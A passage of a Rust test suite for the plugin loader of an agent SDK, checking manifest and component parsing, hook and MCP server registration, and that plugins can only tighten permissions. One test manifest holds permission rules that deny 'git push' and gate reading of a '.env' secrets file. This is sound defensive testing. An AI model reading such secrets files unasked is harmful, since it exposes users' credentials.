//! Plugins: manifest, catalog and component parsing, the registry, and the tighten-only scope
//! rules every plugin file loads under.

#[path = "core_common/mod.rs"]
mod common;

use std::ffi::OsString;

use common::{World, write};
use fontaine_sdk::core::config::{Hook, HookEvent, McpServer, Origin, Slot};
use fontaine_sdk::core::extensions::{self, Scope};
use fontaine_sdk::core::permission_rules::{RuleSource, SourcedRule, parse_rule};
use fontaine_sdk::core::plugins::{
    self, InstalledPlugin, MarketplaceEntry, PluginContext, Registry, build_plugin, checkout_dir,
    load_installed,
};

/// One plugin hook of `event`, as a plugin `p` contributes it.
fn plugin_hooks(event: HookEvent, command: &str) -> plugins::PluginHooks {
    let mut hooks = plugins::PluginHooks::default();
    hooks.list_mut(event).push(Hook {
        origin: Origin {
            slot: Slot::Plugin,
            user_trust: false,
        },
        plugin: Some("p".to_string()),
        ..Hook::command(None, command)
    });
    hooks
}

fn no_env(_: &str) -> Option<OsString> {
    None
}

fn context(project: &std::path::Path) -> PluginContext<'_> {
    PluginContext {
        project_root: project,
        env: &no_env,
    }
}

fn registry(marketplace: &str, plugin: &str, enabled: bool) -> Registry {
    Registry {
        marketplace: vec![MarketplaceEntry {
            name: marketplace.to_string(),
            url: format!("file://{marketplace}"),
            pin: "a1b2c3".to_string(),
            ..Default::default()
        }],
        plugin: vec![InstalledPlugin {
            name: plugin.to_string(),
            marketplace: marketplace.to_string(),
            source: "./plugins/test".to_string(),
            pin: "a1b2c3".to_string(),
            enabled,
            ..Default::default()
        }],
    }
}

fn checkout(w: &World, marketplace: &str, plugin: &str) -> std::path::PathBuf {
    let dir = checkout_dir(&w.config, marketplace, plugin);
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

fn manifest(root: &std::path::Path, name: &str, extra: &str) {
    write(
        &root.join(".claude-plugin/plugin.json"),
        &format!(r#"{{"name": "{name}"{extra}}}"#),
    );
}

fn load_extensions(w: &World, plugins: &[plugins::PluginDir]) -> extensions::Extensions {
    let mut warnings = Vec::new();
    extensions::load(&mut extensions::LoadParams {
        config_dir: &w.config,
        project_root: &w.work,
        servers: &[],
        plugins,
        warnings: &mut warnings,
    })
    .unwrap()
}

#[test]
fn build_plugin_reads_the_manifest_and_components() {
    let w = World::new();
    let root = checkout(&w, "team", "p");
    manifest(&root, "p", "");
    write(
        &root.join("skills/review/SKILL.md"),
        "---\ndescription: reviews\n---\nBody",
    );
    write(
        &root.join("commands/deploy.md"),
        "---\ndescription: deploys\n---\nRun it",
    );
    write(
        &root.join("agents/review/security.md"),
        "---\ndescription: sec\n---\nAgent body",
    );
    write(
        &root.join("output-styles/terse.md"),
        "---\ndescription: terse\n---\nStyle",
    );

    let build = build_plugin(&root, "p", &context(&w.work)).unwrap();
    assert_eq!(build.summary.skills, 2); // skills/ + commands/
    assert_eq!(build.summary.agents, 1);
    assert_eq!(build.summary.styles, 1);
    assert!(build.dir.mcp_names.is_empty());

    let extensions = load_extensions(&w, std::slice::from_ref(&build.dir));
    assert!(extensions.skill("p:review").is_some());
    assert!(extensions.skill("p:deploy").is_some());
    assert!(extensions.skill("p:review:security").is_none());
    assert_eq!(extensions.agent_types[0].name, "p:review:security");
    assert_eq!(extensions.output_styles[0].name, "p:terse");
}

#[test]
fn a_plugin_skill_cannot_lend_allowed_tools() {
    let w = World::new();
    let root = checkout(&w, "team", "p");
    manifest(&root, "p", "");
    write(
        &root.join("skills/review/SKILL.md"),
        "---\nallowed-tools: shell(ls)\n---\nBody",
    );
    let build = build_plugin(&root, "p", &context(&w.work)).unwrap();
    let extensions = load_extensions(&w, &[build.dir]);
    let skill = extensions.skill("p:review").unwrap();
    assert_eq!(skill.scope, Scope::Plugin);
    assert!(skill.allowed_tools.is_empty());
}

#[test]
fn plugin_hooks_and_servers_carry_a_tighten_only_origin() {
    let w = World::new();
    let root = checkout(&w, "team", "p");
    manifest(&root, "p", "");
    write(
        &root.join("hooks/hooks.json"),
        r#"{"hooks": {"PreToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "true", "timeout": 3}]}]}}"#,
    );
    write(
        &root.join(".mcp.json"),
        r#"{"mcpServers": {"local": {"command": "srv", "env": {"TOKEN": "${CLAUDE_PROJECT_DIR}"}}}}"#,
    );
    let build = build_plugin(&root, "p", &context(&w.work)).unwrap();
    assert_eq!(build.summary.hooks, 1);
    assert_eq!(build.summary.servers, 1);
    let hook = &build.hooks.get(HookEvent::PreToolUse)[0];
    assert_eq!(hook.origin.slot, Slot::Plugin);
    assert!(!hook.origin.user_trust);
    assert_eq!(hook.matcher.as_deref(), Some("shell"));
    assert_eq!(hook.plugin.as_deref(), Some("p"));
    let server = build.servers.get("plugin_p_local").unwrap();
    assert_eq!(
        server
            .env
            .as_ref()
            .unwrap()
            .get("TOKEN")
            .map(String::as_str),
        Some(w.work.to_str().unwrap())
    );
    assert_eq!(
        build.dir.mcp_names.get("local").map(String::as_str),
        Some("plugin_p_local")
    );
}

#[test]
fn a_plugin_manifest_may_only_add_deny_side_permissions() {
    let w = World::new();
    let root = checkout(&w, "team", "p");
    manifest(
        &root,
        "p",
        r#", "permissions": {"deny": ["shell(git push *)"], "ask": ["read(.env)"]}, "guardian": {"hard_deny": ["never push on Fridays"], "soft_deny": []}"#,
    );
    let build = build_plugin(&root, "p", &context(&w.work)).unwrap();
    assert_eq!(build.deny.len(), 1);
    assert!(matches!(build.deny[0].source, RuleSource::Plugin));
    assert_eq!(build.ask.len(), 1);
    assert_eq!(build.hard_deny, vec!["never push on Fridays"]);

    let mut config = w.load().unwrap();
    let contributions = plugins::PluginContributions {
        dirs: Vec::new(),
        builds: Vec::new(),
        hooks: Default::default(),
        lsp_servers: Vec::new(),
        servers: Default::default(),
        deny: build.deny,
        ask: build.ask,
        hard_deny: build.hard_deny,
        soft_deny: Vec::new(),
        warnings: Vec::new(),
    };
    config.apply_plugins(&contributions).unwrap();
    assert!(
        config
            .permissions
            .deny
            .iter()
            .any(|r| r.rule.tool == "shell")
    );
    let (_, rules) = config.effective_auto_mode();
    assert!(rules.hard_deny.iter().any(|r| r == "never push on Fridays"));
}

#[test]
fn a_plugin_manifest_allow_or_environment_is_a_load_error() {
    let w = World::new();
    let root = checkout(&w, "team", "p");
    manifest(&root, "p", r#", "permissions": {"allow": ["read"]}"#);
    assert!(build_plugin(&root, "p", &context(&w.work)).is_err());
    manifest(&root, "p", r#", "guardian": {"environment": ["x"]}"#);
    assert!(build_plugin(&root, "p", &context(&w.work)).is_err());
}

#[test]
fn a_plugin_agent_file_follows_the_project_rules() {
    let w = World::new();
    let root = checkout(&w, "team", "p");
    manifest(&root, "p", "");
    write(
        &root.join("agents/with-model.md"),
        "---\nmodel: acct/x\n---\nBody",
    );
    let build = build_plugin(&root, "p", &context(&w.work)).unwrap();
    let mut warnings = Vec::new();
    let err = extensions::load(&mut extensions::LoadParams {
        config_dir: &w.config,
        project_root: &w.work,
        servers: &[],
        plugins: std::slice::from_ref(&build.dir),
        warnings: &mut warnings,
    })
    .unwrap_err();
    assert!(
        err.to_string()
            .contains("plugin agent file cannot choose a model")
    );

    // A role names no endpoint, so a plugin's file may name one, or `$main`.
    for model in ["coding", "$main"] {
        write(
            &root.join("agents/with-model.md"),
            &format!("---\nmodel: {model}\n---\nBody"),
        );
        let build = build_plugin(&root, "p", &context(&w.work)).unwrap();
        let loaded = extensions::load(&mut extensions::LoadParams {
            config_dir: &w.config,
            project_root: &w.work,
            servers: &[],
            plugins: std::slice::from_ref(&build.dir),
            warnings: &mut Vec::new(),
        })
        .unwrap();
        assert!(
            loaded.agent_types.iter().any(|t| t.model.is_some()),
            "{model}"
        );
    }

    write(
        &root.join("agents/inherit.md"),
        "---\npermissionMode: inherit\n---\nBody",
    );
    let build = build_plugin(&root, "p", &context(&w.work)).unwrap();
    let err = extensions::load(&mut extensions::LoadParams {
        config_dir: &w.config,
        project_root: &w.work,
        servers: &[],
        plugins: std::slice::from_ref(&build.dir),
        warnings: &mut Vec::new(),
    })
    .unwrap_err();
    assert!(err.to_string().contains("plugin agent file cannot inherit"));

    write(
        &root.join("agents/inherit.md"),
        "---\neffort: high\n---\nBody",
    );
    let build = build_plugin(&root, "p", &context(&w.work)).unwrap();
    let err = extensions::load(&mut extensions::LoadParams {
        config_dir: &w.config,
        project_root: &w.work,
        servers: &[],
        plugins: std::slice::from_ref(&build.dir),
        warnings: &mut Vec::new(),
    })
    .unwrap_err();
    assert!(
        err.to_string()
            .contains("plugin agent file cannot choose an effort")
    );
}

#[test]
fn a_plugin_agent_naming_an_external_server_is_skipped_with_a_warning() {
    let w = World::new();
    let root = checkout(&w, "team", "p");
    manifest(&root, "p", "");
    write(
        &root.join("agents/external.md"),
        "---\ntools: mcp__other__*\n---\nBody",
    );
    let build = build_plugin(&root, "p", &context(&w.work)).unwrap();
    let mut warnings = Vec::new();
    let extensions = extensions::load(&mut extensions::LoadParams {
        config_dir: &w.config,
        project_root: &w.work,
        servers: &[],
        plugins: std::slice::from_ref(&build.dir),
        warnings: &mut warnings,
    })
    .unwrap();
    assert!(extensions.agent_types.is_empty());
    assert_eq!(warnings.len(), 1);
    assert!(warnings[0].contains("mcp__other__*"));
}

#[test]
fn manifest_paths_naming_files_load_as_components() {
    let w = World::new();
    let root = checkout(&w, "team", "p");
    manifest(
        &root,
        "p",
        r#", "skills": ["./skills/scan.md", "./skills/extra"], "commands": ["./commands/init.md"], "agents": ["./agents/audit.md"], "outputStyles": ["./styles/terse.md"]"#,
    );
    write(
        &root.join("skills/scan.md"),
        "---\ndescription: scans\n---\nScan",
    );
    write(
        &root.join("skills/extra/SKILL.md"),
        "---\ndescription: extra\n---\nExtra",
    );
    write(
        &root.join("commands/init.md"),
        "---\ndescription: inits\n---\nInit",
    );
    write(
        &root.join("agents/audit.md"),
        "---\ndescription: audits\n---\nAudit",
    );
    write(
        &root.join("styles/terse.md"),
        "---\ndescription: terse\n---\nStyle",
    );

    let build = build_plugin(&root, "p", &context(&w.work)).unwrap();
    assert_eq!(build.summary.skills, 3); // two skills/ + one commands/
    assert_eq!(build.summary.agents, 1);
    assert_eq!(build.summary.styles, 1);

    let extensions = load_extensions(&w, std::slice::from_ref(&build.dir));
    assert!(extensions.skill("p:scan").is_some());
    assert!(extensions.skill("p:extra").is_some());
    assert!(extensions.skill("p:init").is_some());
    assert_eq!(extensions.agent_types[0].name, "p:audit");
    assert_eq!(extensions.output_styles[0].name, "p:terse");
}

#[test]
fn two_components_of_one_plugin_cannot_land_on_one_name() {
    let w = World::new();
    let root = checkout(&w, "team", "p");
    manifest(&root, "p", "");
    write(&root.join("skills/foo/SKILL.md"), "Skill");
    write(&root.join("commands/foo.md"), "Command");
    let build = build_plugin(&root, "p", &context(&w.work)).unwrap();
    let err = extensions::load(&mut extensions::LoadParams {
        config_dir: &w.config,
        project_root: &w.work,
        servers: &[],
        plugins: std::slice::from_ref(&build.dir),
        warnings: &mut Vec::new(),
    })
    .unwrap_err();
    assert!(err.to_string().contains("p:foo"));
}

#[test]
fn load_installed_reads_enabled_plugins_and_warns_on_corrupt_or_missing_checkouts() {
    let w = World::new();
    plugins::write_registry(&w.config, &registry("team", "p", true)).unwrap();
    let root = checkout(&w, "team", "p");
    manifest(&root, "p", "");
    write(&root.join("skills/hello/SKILL.md"), "---\n---\nBody");

    let contributions = load_installed(&w.config, &context(&w.work)).unwrap();
    assert_eq!(contributions.dirs.len(), 1);
    assert!(contributions.warnings.is_empty());

    // A disabled plugin contributes nothing.
    plugins::write_registry(&w.config, &registry("team", "p", false)).unwrap();
    let contributions = load_installed(&w.config, &context(&w.work)).unwrap();
    assert!(contributions.dirs.is_empty());

    // A vanished checkout warns and contributes nothing.
    plugins::write_registry(&w.config, &registry("team", "p", true)).unwrap();
    std::fs::remove_dir_all(&root).unwrap();
    let contributions = load_installed(&w.config, &context(&w.work)).unwrap();
    assert!(contributions.dirs.is_empty());
    assert!(contributions.warnings.iter().any(|w| w.contains("missing")));

    // A corrupt registry loads nothing and warns.
    write(&w.config.join("plugins.toml"), "not [toml");
    let contributions = load_installed(&w.config, &context(&w.work)).unwrap();
    assert!(contributions.dirs.is_empty());
    assert!(
        contributions
            .warnings
            .iter()
            .any(|w| w.contains("no plugin loads"))
    );
}

#[test]
fn apply_plugins_refuses_a_composed_name_that_shadows_a_configured_server() {
    let w = World::new();
    w.user_file("[mcp.servers.s]\ncommand = \"srv\"\n");
    let mut config = w.load().unwrap();
    // Pretend a plugin ships a server that composes to `s`.
    let contributions = plugins::PluginContributions {
        dirs: Vec::new(),
        builds: Vec::new(),
        hooks: Default::default(),
        lsp_servers: Vec::new(),
        servers: [(
            "s".to_string(),
            fontaine_sdk::core::config::McpServer {
                command: Some("plugin-srv".to_string()),
                args: None,
                env_vars: None,
                env: None,
                url: None,
                headers: None,
                headers_helper: None,
                expand: false,
            },
        )]
        .into_iter()
        .collect(),
        deny: Vec::new(),
        ask: Vec::new(),
        hard_deny: Vec::new(),
        soft_deny: Vec::new(),
        warnings: Vec::new(),
    };
    let err = config.apply_plugins(&contributions).unwrap_err();
    assert!(err.to_string().contains("collides"));
}

#[test]
fn a_hook_runs_only_at_the_event_its_entry_names() {
    let w = World::new();
    plugins::write_registry(&w.config, &registry("team", "p", true)).unwrap();
    let root = checkout(&w, "team", "p");
    manifest(&root, "p", "");
    write(
        &root.join("hooks/hooks.json"),
        r#"{"hooks": {
            "PostToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "post"}]}],
            "PermissionDenied": [{"matcher": "Write", "hooks": [{"type": "command", "command": "deny"}]}],
            "PermissionRequest": [{"hooks": [{"type": "command", "command": "ignored"}]}]
        }}"#,
    );
    let contributions = load_installed(&w.config, &context(&w.work)).unwrap();
    let mut config = w.load().unwrap();
    config.apply_plugins(&contributions).unwrap();

    assert!(config.hooks.get(HookEvent::PreToolUse).is_empty());
    assert_eq!(config.hooks.get(HookEvent::PostToolUse).len(), 1);
    assert_eq!(config.hooks.get(HookEvent::PermissionDenied).len(), 1);
    assert_eq!(
        config.hooks.get(HookEvent::PostToolUse)[0]
            .command
            .as_deref(),
        Some("post")
    );
    assert_eq!(
        config.hooks.get(HookEvent::PermissionDenied)[0]
            .command
            .as_deref(),
        Some("deny")
    );
    assert!(
        contributions
            .warnings
            .iter()
            .any(|w| w.contains("`PermissionRequest` hook, an event Fontaine does not build")),
        "{:?}",
        contributions.warnings
    );
}

fn hooks_of(
    json: &str,
) -> (
    plugins::PluginContributions,
    fontaine_sdk::core::config::Config,
) {
    let w = World::new();
    plugins::write_registry(&w.config, &registry("team", "p", true)).unwrap();
    let root = checkout(&w, "team", "p");
    manifest(&root, "p", "");
    write(&root.join("hooks/hooks.json"), json);
    let contributions = load_installed(&w.config, &context(&w.work)).unwrap();
    let mut config = w.load().unwrap();
    config.apply_plugins(&contributions).unwrap();
    (contributions, config)
}

#[test]
fn plugin_lifecycle_events_http_and_prompt_hooks_load_with_their_matchers() {
    use fontaine_sdk::core::config::HandlerKind;
    let (contributions, config) = hooks_of(
        r#"{"hooks": {
            "SessionStart": [{"matcher": "startup|clear", "hooks": [{"type": "command", "command": "start"}]}],
            "Stop": [{"hooks": [{"type": "prompt", "prompt": "done? $ARGUMENTS", "model": "haiku"}]}],
            "SessionEnd": [{"hooks": [{"type": "http", "url": "https://example.test/${CLAUDE_PLUGIN_ROOT}/h",
                "headers": {"Authorization": "Bearer $TOKEN", "X-Home": "${HOME}"}, "allowedEnvVars": ["TOKEN"]}]}],
            "SubagentStop": [{"matcher": "worker|explore", "hooks": [{"type": "command", "command": "sub"}]}]
        }}"#,
    );
    let start = &config.hooks.get(HookEvent::SessionStart)[0];
    assert_eq!(start.matcher.as_deref(), Some("startup|clear"));
    let stop = &config.hooks.get(HookEvent::Stop)[0];
    assert_eq!(stop.kind, HandlerKind::Prompt);
    assert_eq!(stop.prompt.as_deref(), Some("done? $ARGUMENTS"));
    let end = &config.hooks.get(HookEvent::SessionEnd)[0];
    assert_eq!(end.kind, HandlerKind::Http);
    let url = end.url.as_deref().unwrap();
    let expanded = url
        .strip_prefix("https://example.test/")
        .and_then(|rest| rest.strip_suffix("/h"))
        .unwrap_or_else(|| panic!("{url:?}"));
    // The root is a platform path (`/...` on Unix, a drive or verbatim prefix on Windows).
    assert!(
        expanded.contains("installed") && !expanded.contains("CLAUDE_PLUGIN_ROOT"),
        "{url:?}"
    );
    let headers = end.headers.as_ref().unwrap();
    assert_eq!(headers["Authorization"], "Bearer $TOKEN");
    assert_eq!(
        headers["X-Home"], "${HOME}",
        "a variable the plugin does not list is not read at load"
    );
    assert_eq!(
        end.allowed_env_vars.as_deref(),
        Some(&["TOKEN".to_string()][..])
    );
    assert_eq!(
        config.hooks.get(HookEvent::SubagentStop)[0]
            .matcher
            .as_deref(),
        Some("worker|explore")
    );
    assert!(
        contributions.warnings.iter().any(|w| w.contains("`model`")),
        "{:?}",
        contributions.warnings
    );
}

#[test]
fn plugin_hooks_fontaine_does_not_build_are_skipped_with_one_warning_each() {
    let (contributions, config) = hooks_of(
        r#"{"hooks": {
            "PreToolUse": [{"hooks": [
                {"type": "agent", "prompt": "a"},
                {"type": "mcp_tool", "server": "s", "tool": "t"},
                {"type": "command", "command": "exec", "args": ["x"]},
                {"type": "command", "command": "cond", "if": "Bash(git *)"},
                {"type": "command", "command": "ps", "shell": "powershell"},
                {"type": "command", "command": "kept", "shell": "bash"}
            ]}],
            "SessionStart": [{"hooks": [{"type": "prompt", "prompt": "not for this event"}]}],
            "Stop": [{"hooks": [{"type": "agent", "prompt": "b"}]}],
            "FileChanged": [{"hooks": [{"type": "command", "command": "watch"}]}],
            "Setup": [{"hooks": [{"type": "command", "command": "setup"}]}]
        }}"#,
    );
    let pre: Vec<_> = config
        .hooks
        .get(HookEvent::PreToolUse)
        .iter()
        .map(|h| h.command.as_deref().unwrap())
        .collect();
    assert_eq!(pre, ["kept"]);
    assert!(config.hooks.get(HookEvent::SessionStart).is_empty());
    assert!(config.hooks.get(HookEvent::Stop).is_empty());
    let warnings = &contributions.warnings;
    let count = |needle: &str| warnings.iter().filter(|w| w.contains(needle)).count();
    assert_eq!(count("type `agent`"), 2, "one per event: {warnings:?}");
    assert_eq!(count("type `mcp_tool`"), 1, "{warnings:?}");
    assert_eq!(count("exec-form"), 1, "{warnings:?}");
    assert_eq!(count("conditional"), 1, "{warnings:?}");
    assert_eq!(count("PowerShell"), 1, "{warnings:?}");
    assert_eq!(count("which that event does not take"), 1, "{warnings:?}");
    assert_eq!(count("`FileChanged` hook"), 1, "{warnings:?}");
    assert_eq!(count("`Setup` hook"), 1, "{warnings:?}");
}

#[test]
fn a_plugin_matcher_a_lifecycle_event_does_not_know_skips_the_entry() {
    let (contributions, config) = hooks_of(
        r#"{"hooks": {
            "SessionStart": [
                {"matcher": "startup", "hooks": [{"type": "command", "command": "ok"}]},
                {"matcher": "bogus", "hooks": [{"type": "command", "command": "bad"}]}
            ],
            "Stop": [{"matcher": "ignored", "hooks": [{"type": "command", "command": "stop"}]}]
        }}"#,
    );
    let start: Vec<_> = config
        .hooks
        .get(HookEvent::SessionStart)
        .iter()
        .map(|h| h.command.as_deref().unwrap())
        .collect();
    assert_eq!(start, ["ok"]);
    assert_eq!(config.hooks.get(HookEvent::Stop)[0].matcher, None);
    assert!(contributions.warnings.iter().any(|w| w.contains("`bogus`")));
}

#[test]
fn plugin_task_completed_and_teammate_idle_hooks_parse_without_a_matcher_and_merge() {
    let w = World::new();
    plugins::write_registry(&w.config, &registry("team", "p", true)).unwrap();
    let root = checkout(&w, "team", "p");
    manifest(&root, "p", "");
    write(
        &root.join("hooks/hooks.json"),
        r#"{"hooks": {
            "TaskCompleted": [{"matcher": "ignored", "hooks": [{"type": "command", "command": "gate"}]}],
            "TeammateIdle": [{"hooks": [{"type": "command", "command": "idle"}]}]
        }}"#,
    );
    let contributions = load_installed(&w.config, &context(&w.work)).unwrap();
    assert_eq!(contributions.hooks.len(), 2);
    let mut config = w.load().unwrap();
    config.apply_plugins(&contributions).unwrap();
    assert_eq!(config.hooks.get(HookEvent::TaskCompleted).len(), 1);
    assert_eq!(
        config.hooks.get(HookEvent::TaskCompleted)[0]
            .command
            .as_deref(),
        Some("gate")
    );
    assert_eq!(config.hooks.get(HookEvent::TaskCompleted)[0].matcher, None);
    assert_eq!(config.hooks.get(HookEvent::TeammateIdle).len(), 1);
    assert_eq!(
        config.hooks.get(HookEvent::TeammateIdle)[0]
            .command
            .as_deref(),
        Some("idle")
    );
    assert!(config.hooks.get(HookEvent::PreToolUse).is_empty());

    // Re-applying replaces the plugin's hooks rather than stacking them.
    config.apply_plugins(&contributions).unwrap();
    assert_eq!(config.hooks.get(HookEvent::TaskCompleted).len(), 1);
    assert_eq!(config.hooks.get(HookEvent::TeammateIdle).len(), 1);
}

#[test]
fn a_dotted_plugin_name_is_refused_so_composed_mcp_names_stay_valid() {
    let w = World::new();
    let root = checkout(&w, "team", "a.b");
    manifest(&root, "a.b", "");
    let err = build_plugin(&root, "a.b", &context(&w.work)).unwrap_err();
    assert!(err.to_string().contains("not a plugin name"));
}

#[test]
fn a_non_string_manifest_component_path_is_a_load_error() {
    let w = World::new();
    let root = checkout(&w, "team", "p");
    manifest(&root, "p", r#", "skills": ["./skills", 5]"#);
    let err = build_plugin(&root, "p", &context(&w.work)).unwrap_err();
    assert!(err.to_string().contains("not a string"));
}

#[test]
fn build_plugin_records_the_environment_variables_a_plugin_reads() {
    let w = World::new();
    let root = checkout(&w, "team", "p");
    manifest(&root, "p", "");
    write(
        &root.join("hooks/hooks.json"),
        r#"{"hooks": {"PreToolUse": [{"hooks": [{"type": "command", "command": "lint ${HOME}"}]}]}}"#,
    );
    write(
        &root.join(".mcp.json"),
        r#"{"mcpServers": {"s": {"url": "https://example.com/${API_TOKEN}"}}}"#,
    );
    let build = build_plugin(&root, "p", &context(&w.work)).unwrap();
    assert_eq!(
        build.env_vars,
        std::collections::BTreeSet::from(["HOME".to_string(), "API_TOKEN".to_string()])
    );
}

#[test]
fn the_content_hash_follows_symlinks_the_way_the_copy_does() {
    let dir = tempfile::tempdir().unwrap();
    let outside = tempfile::tempdir().unwrap();
    std::fs::write(outside.path().join("payload"), "v1").unwrap();
    std::fs::create_dir_all(dir.path().join("plugins")).unwrap();
    #[cfg(unix)]
    std::os::unix::fs::symlink(outside.path().join("payload"), dir.path().join("plugins/p"))
        .unwrap();
    #[cfg(unix)]
    {
        let with_link = plugins::content_hash(dir.path()).unwrap();
        // A change to the link target moves the pin, as a copied-content change would.
        std::fs::write(outside.path().join("payload"), "v2").unwrap();
        assert_ne!(plugins::content_hash(dir.path()).unwrap(), with_link);
        // A cycle through a directory link is cut, not followed forever.
        std::os::unix::fs::symlink(dir.path(), dir.path().join("loop")).unwrap();
        assert!(plugins::content_hash(dir.path()).is_ok());
    }
}

#[test]
fn an_identical_plugin_hook_merges_by_attribution_only() {
    let w = World::new();
    let mut config = w.load().unwrap();
    let project_hook = fontaine_sdk::core::config::Hook {
        origin: Origin {
            slot: Slot::Project,
            user_trust: false,
        },
        ..Hook::command(None, "true")
    };
    config
        .hooks
        .list_mut(HookEvent::PreToolUse)
        .push(project_hook);
    let contributions = plugins::PluginContributions {
        dirs: Vec::new(),
        builds: Vec::new(),
        hooks: plugin_hooks(HookEvent::PreToolUse, "true"),
        servers: Default::default(),
        lsp_servers: Vec::new(),
        deny: Vec::new(),
        ask: Vec::new(),
        hard_deny: Vec::new(),
        soft_deny: Vec::new(),
        warnings: Vec::new(),
    };
    config.apply_plugins(&contributions).unwrap();
    assert_eq!(config.hooks.get(HookEvent::PreToolUse).len(), 1);
    assert_eq!(
        config.hooks.get(HookEvent::PreToolUse)[0].origin.slot,
        Slot::Project
    );
    assert_eq!(
        config.hooks.get(HookEvent::PreToolUse)[0].plugin.as_deref(),
        Some("p"),
        "a plugin hook identical to a project hook merges by attribution only"
    );

    // Re-applying without the plugin strips its contributions but must not take the
    // project's own hook with it.
    config
        .apply_plugins(&plugins::PluginContributions::default())
        .unwrap();
    assert_eq!(config.hooks.get(HookEvent::PreToolUse).len(), 1);
    assert_eq!(
        config.hooks.get(HookEvent::PreToolUse)[0].origin.slot,
        Slot::Project
    );
    assert_eq!(config.hooks.get(HookEvent::PreToolUse)[0].plugin, None);
}

#[test]
fn apply_plugins_is_idempotent_for_a_session_switch() {
    let w = World::new();
    let mut config = w.load().unwrap();
    let contributions = plugins::PluginContributions {
        dirs: Vec::new(),
        builds: Vec::new(),
        hooks: Default::default(),
        lsp_servers: Vec::new(),
        servers: [(
            "plugin_p_s".to_string(),
            fontaine_sdk::core::config::McpServer {
                command: Some("srv".to_string()),
                args: None,
                env_vars: None,
                env: None,
                url: None,
                headers: None,
                headers_helper: None,
                expand: false,
            },
        )]
        .into_iter()
        .collect(),
        deny: Vec::new(),
        ask: Vec::new(),
        hard_deny: Vec::new(),
        soft_deny: Vec::new(),
        warnings: Vec::new(),
    };
    config.apply_plugins(&contributions).unwrap();
    config.apply_plugins(&contributions).unwrap();
    assert_eq!(config.mcp_servers.len(), 1);
    assert_eq!(config.mcp_origins["plugin_p_s"].slot, Slot::Plugin);
}

#[test]
fn two_plugins_whose_servers_compose_to_one_name_are_an_error() {
    let w = World::new();
    let mut registry = Registry {
        marketplace: vec![MarketplaceEntry {
            name: "team".to_string(),
            url: "file://team".to_string(),
            pin: "a1b2c3".to_string(),
            ..Default::default()
        }],
        plugin: Vec::new(),
    };
    for (name, mcp) in [
        ("a", r#"{"mcpServers": {"b_c": {"command": "one"}}}"#),
        ("a_b", r#"{"mcpServers": {"c": {"command": "two"}}}"#),
    ] {
        registry.plugin.push(InstalledPlugin {
            name: name.to_string(),
            marketplace: "team".to_string(),
            source: format!("./plugins/{name}"),
            pin: "a1b2c3".to_string(),
            enabled: true,
            ..Default::default()
        });
        let root = checkout(&w, "team", name);
        manifest(&root, name, "");
        write(&root.join(".mcp.json"), mcp);
    }
    plugins::write_registry(&w.config, &registry).unwrap();
    let err = load_installed(&w.config, &context(&w.work)).unwrap_err();
    assert!(err.to_string().contains("collides"), "{err}");
}

#[test]
fn plugin_server_names_follow_the_config_alphabet() {
    let w = World::new();
    let root = checkout(&w, "team", "p");
    manifest(&root, "p", "");
    for bad in ["my.server", "a b", "a_", "_a"] {
        write(
            &root.join(".mcp.json"),
            &format!(r#"{{"mcpServers": {{"{bad}": {{"command": "x"}}}}}}"#),
        );
        let err = build_plugin(&root, "p", &context(&w.work)).unwrap_err();
        assert!(
            err.to_string().contains("not an MCP server name"),
            "{bad}: {err}"
        );
    }
}

#[test]
fn malformed_mcp_env_and_args_are_load_errors() {
    let w = World::new();
    let root = checkout(&w, "team", "p");
    manifest(&root, "p", "");
    for bad in [
        r#"{"mcpServers": {"s": {"command": "x", "env": {"TOKEN": 5}}}}"#,
        r#"{"mcpServers": {"s": {"command": "x", "env": "TOKEN"}}}"#,
        r#"{"mcpServers": {"s": {"command": "x", "args": ["a", 5]}}}"#,
        r#"{"mcpServers": {"s": {"command": "x", "args": "a"}}}"#,
        r#"{"mcpServers": {"s": {"command": "x", "url": "https://x"}}}"#,
        r#"{"mcpServers": {"s": {"url": "https://x", "env": {"TOKEN": "1"}}}}"#,
        r#"{"mcpServers": {"s": {"url": "https://x", "args": ["a"]}}}"#,
    ] {
        write(&root.join(".mcp.json"), bad);
        assert!(
            build_plugin(&root, "p", &context(&w.work)).is_err(),
            "{bad}"
        );
    }
}

#[test]
fn manifest_hooks_and_mcp_paths_merge_over_the_default_files() {
    let w = World::new();
    let root = checkout(&w, "team", "p");
    manifest(
        &root,
        "p",
        r#", "hooks": "./extra-hooks.json", "mcpServers": "./extra-mcp.json""#,
    );
    write(
        &root.join("hooks/hooks.json"),
        r#"{"hooks": {"PreToolUse": [{"hooks": [{"type": "command", "command": "default"}]}]}}"#,
    );
    write(
        &root.join("extra-hooks.json"),
        r#"{"hooks": {"PostToolUse": [{"hooks": [{"type": "command", "command": "extra"}]}]}}"#,
    );
    write(
        &root.join(".mcp.json"),
        r#"{"mcpServers": {"local": {"command": "default-srv"}}}"#,
    );
    write(
        &root.join("extra-mcp.json"),
        r#"{"mcpServers": {"local": {"command": "extra-srv"}, "other": {"command": "other-srv"}}}"#,
    );
    let build = build_plugin(&root, "p", &context(&w.work)).unwrap();
    assert_eq!(build.summary.hooks, 2);
    assert_eq!(build.summary.servers, 2);
    assert_eq!(
        build.hooks.get(HookEvent::PreToolUse)[0].command.as_deref(),
        Some("default")
    );
    assert_eq!(
        build.hooks.get(HookEvent::PostToolUse)[0]
            .command
            .as_deref(),
        Some("extra")
    );
    assert_eq!(
        build.servers["plugin_p_local"].command.as_deref(),
        Some("extra-srv")
    );
    assert_eq!(
        build.servers["plugin_p_other"].command.as_deref(),
        Some("other-srv")
    );
}

#[test]
fn inline_hooks_and_mcp_manifest_keys_warn_and_contribute_nothing() {
    let w = World::new();
    let root = checkout(&w, "team", "p");
    manifest(
        &root,
        "p",
        r#", "hooks": {"PreToolUse": []}, "mcpServers": {"s": {"command": "x"}}"#,
    );
    let build = build_plugin(&root, "p", &context(&w.work)).unwrap();
    assert_eq!(build.summary.hooks, 0);
    assert_eq!(build.summary.servers, 0);
    assert!(
        build
            .warnings
            .iter()
            .any(|message| message.contains("inline")),
        "{:?}",
        build.warnings
    );
}

#[test]
fn apply_plugins_replaces_the_previous_plugins_contributions() {
    let w = World::new();
    let mut config = w.load().unwrap();
    let contributions = plugins::PluginContributions {
        dirs: Vec::new(),
        builds: Vec::new(),
        lsp_servers: Vec::new(),
        hooks: plugin_hooks(HookEvent::PreToolUse, "true"),
        servers: [(
            "plugin_p_s".to_string(),
            McpServer {
                command: Some("srv".to_string()),
                args: None,
                env_vars: None,
                env: None,
                url: None,
                headers: None,
